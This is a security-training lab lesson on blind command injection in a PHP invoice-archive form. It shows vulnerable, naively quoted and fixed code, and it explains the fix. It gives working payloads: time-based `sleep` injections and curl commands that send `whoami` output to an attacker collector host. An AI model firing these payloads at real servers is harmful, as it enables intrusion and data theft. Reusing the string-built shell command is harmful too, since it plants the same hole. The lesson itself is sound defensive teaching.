---
id: cmdi-blind
category: A03
vulnerability: Command injection
title: A blind command injection in the invoice archive
target: intranet
entry: finance/archive
modes: vulnerable, naive, fixed
order: 170
cwe: CWE-78
severity: 5
severity_reason: Runs any command on the intranet server, without seeing the output
guide-1-field: label
guide-1-submit: default
guide-2-field: label
guide-2-submit: default
guide-5-field: label
guide-5-submit: default
guide-6-field: label
guide-6-submit: default
guide-8-field: label
guide-8-submit: default
guide-4-field: label
guide-4-submit: default
guide-1-why: The label is pasted into a `tar` command that a shell runs. `;` ends tar's command, `sleep 3` is ours, and `#` makes the rest a comment. The page shows nothing, but it answers three seconds late.
guide-2-why: Make the server tell us: `curl` calls the attacker's collector, and `$(whoami)` puts the answer in the path. The server runs it; the page still says only "couldn't create".
guide-3-why: The collector's Callbacks page for this mode: one row from the intranet server, `10.68.0.13`, whose path ends in `www-data`, the user the web server runs as.
guide-4-why: The naive fix puts the archive path in double quotes, so `;` and `#` are characters of a strange file name: the answer is fast, and `sleep` never ran.
guide-5-why: The naive fix puts the archive path in double quotes, so `;` and `#` are just characters. But inside double quotes the shell still runs `$( )`: three seconds again.
guide-6-why: The same call to the collector, inside `$( )`: no semicolon needed. The shell runs the inner `$(whoami)`, then curl.
guide-7-why: The Callbacks page for Naive: the intranet server called back again, with `www-data` in the path.
guide-8-why: Fixed allows only letters, digits, `-` and `_` in a label and runs tar from an argument list, with no shell: the payload is refused at once and nothing reaches the collector.
summary-vulnerability: The Invoice archive pastes the label into a `tar` shell command, so `;` and `$( )` run commands, but the page never shows their output.
summary-exploit: A label that calls the collector with `$(whoami)` in the path sends the answer, `www-data`, to the Callbacks page.
summary-fix: `tar` runs from an argument list with no shell, and the label must be letters, digits, `-` and `_`.
guide-3-highlight: /oob/vulnerable/www-data
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html
source: intranet/src/variants/cmdi-blind
---

## What

Finance's **Invoice archive** packs a month's invoices into one `.tar.gz` for the auditors, under a
label of your choice. Behind it the PHP code builds the text
`tar -czf /tmp/archives/<label>.tar.gz …` and hands it to a shell, just like the network check in
the previous lesson.

The difference is the page. It never shows what the command printed: only "Your archive is ready"
or "We couldn't create the archive." That is **blind** command injection. The injected command
still runs, but its output never reaches the attacker. They learn in two other ways: by **time**
(a command that waits makes the page slow) and **out of band** (a command that calls a server the
attacker controls).

## Demo

**1. Vulnerable.** First the tool as Finance uses it: keep *October 2026*, type `october-close` as
the label and press Create archive. "Your archive is ready", with a link to the file. Now add a
command after a semicolon, and end the line with `#` so the rest of tar's arguments become a
comment:

```victim
x; sleep 3 #
```

The page says "We couldn't create the archive." Nothing on the page shows that anything ran. But the
page took three seconds to answer, and the trace shows why: the shell command, then `finished after
3.0 s`. The server ran `sleep 3`. A yes-or-no question asked through time works for anything:
`[ "$(whoami)" = root ] && sleep 3` is slow only when the answer is yes.

Time is slow for reading data. Faster is to make the server send it. The attacker box runs a
collector on the lab network, `10.68.0.20:8000`, that logs every request. This label calls it with
the output of `whoami` in the path:

```victim
x; curl -s http://10.68.0.20:8000/oob/vulnerable/$(whoami) #
```

The page says "couldn't create" again. Open the collector's Callbacks page for this mode:

```attacker-web
loot/oob
```

One row, from `10.68.0.13` (the intranet server), with the path `/oob/vulnerable/www-data`: the server
ran `whoami` as the Apache user and sent the answer to the attacker.

**2. Naive fix.** Switch to *Naive fix* (press `2`) and send the first label again:

```victim
x; sleep 3 #
```

The answer is fast now, and it is "We couldn't create the archive." The developer put the archive's path in double
quotes, so `;` and `#` are just characters in a strange file name. tar packed the invoices under
that name, and the page, which only links archive names it can serve, gave up. But inside double
quotes the shell still runs `$( )`:

```victim
$(sleep 3)
```

Three seconds again (`finished after 3.0 s` in the trace). And the same out-of-band call, without a
semicolon:

```victim
$(curl -s http://10.68.0.20:8000/oob/naive/$(whoami))
```

```attacker-web
loot/oob
```

`/oob/naive/www-data` from `10.68.0.13`, once more.

**3. Fixed.** Switch to *Fixed* (press `3`) and try the first label again:

```victim
x; sleep 3 #
```

It is answered at once with "Use letters, digits, - and _ in the label.", and so is every label
above; nothing reaches the collector. `october-close` still gives a ready archive. The trace shows tar
as an argument list, marked `(no shell)`. The collector's [Loot page](http://{{collector}}/) lists
everything it logged, in every mode.

## Why

`vulnerable.php` builds one string and runs it in a shell:

```php
$command = 'mkdir -p /tmp/archives && tar -czf /tmp/archives/' . $label . '.tar.gz -C /var/www/data/invoices ' . $month;
exec($command, $out, $status);
```

- `exec` runs `/bin/sh -c "<the string>"`, and `$label` is pasted into the middle of it. A `;` ends
  tar's command and starts the attacker's, and `#` turns the rest of the line into a comment.
- The code throws the output away and the page shows only success or failure. That hides the
  result from the attacker, not the command from the shell. Whatever runs, runs.

`naive.php` puts the path in double quotes:

```php
$command = 'mkdir -p /tmp/archives && tar -czf "/tmp/archives/' . $label . '.tar.gz" -C /var/www/data/invoices ' . $month;
```

- Double quotes stop word splitting, `;` and `#`. They do not stop expansion: the shell still runs
  `$( )` and backticks, and expands `$VARIABLES`, inside them. A label with a `"` in it closes the
  quotes as well.
- Quoting by hand is a blocklist in disguise. It needs to know every rule of the shell's quoting,
  and gets one wrong.

## Fix

`fixed.php` accepts only what a label and a month look like:

```php
if (!cmdi_archive_month_ok($month)) {
    return cmdi_archive_page($req, null, CMDI_ARCHIVE_MONTH_REFUSED);
}
if ($label === null || !preg_match('/^[A-Za-z0-9_-]{1,40}$/D', $label)) {
    return cmdi_archive_page($req, null, 'Use letters, digits, - and _ in the label.');
}
```

And it runs tar without a shell:

```php
$argv = ['tar', '-czf', "/tmp/archives/$label.tar.gz", '-C', '/var/www/data/invoices', $month];
$process = proc_open($argv, [0 => ['file', '/dev/null', 'r'], 1 => ['file', '/dev/null', 'w'], 2 => ['file', '/dev/null', 'w']], $pipes);
```

- **No shell: an argument list.** Given an array, `proc_open` starts `tar` directly, and the archive's
  path arrives as one argument, whatever it contains. `$(sleep 3)` would just be a strange file name.
  `mkdir -p` is PHP's own `mkdir()` now, so no shell is needed for it either.
- **An allowlist for each input.** The label is letters, digits, `-` and `_`, 1 to 40 of them, so it
  never holds a `/`, a space or shell syntax. The month must be one of the months on file. The `D`
  modifier makes `$` mean the very end of the text. Because the path starts with `/tmp/archives/`,
  a label such as `-x` can't be read as one of tar's options.
- **Output-less is not safe.** Hiding a command's output, or its errors, changes what the attacker
  sees, not what the server runs. Timing and out-of-band calls read the answer anyway, and a command
  that deletes or changes files needs no answer at all. Treat every command built from input as
  exploitable, whatever the page shows.
- **Better still: no command.** PHP's `PharData` writes a `.tar.gz` itself, with no process at all.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- Blind command injection is still command injection: `sleep` answers by time, a call to the
  attacker's server answers out of band. Hiding output protects nothing.
- Quoting the input by hand does not help: double quotes still expand `$( )`. Run programs from an
  argument list (`proc_open` with an array in PHP, `execFile` in Node.js, `subprocess.run([...])` in
  Python) and validate each input against an allowlist.
- Containment helps too: a server that can't make outgoing connections can't call the collector.
  Egress filtering is a second layer, not the fix.
- Weakness: [CWE-78: Improper Neutralization of Special Elements used in an OS Command](https://cwe.mitre.org/data/definitions/78.html).
- Further reading: the [OWASP OS Command Injection Defense Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html).
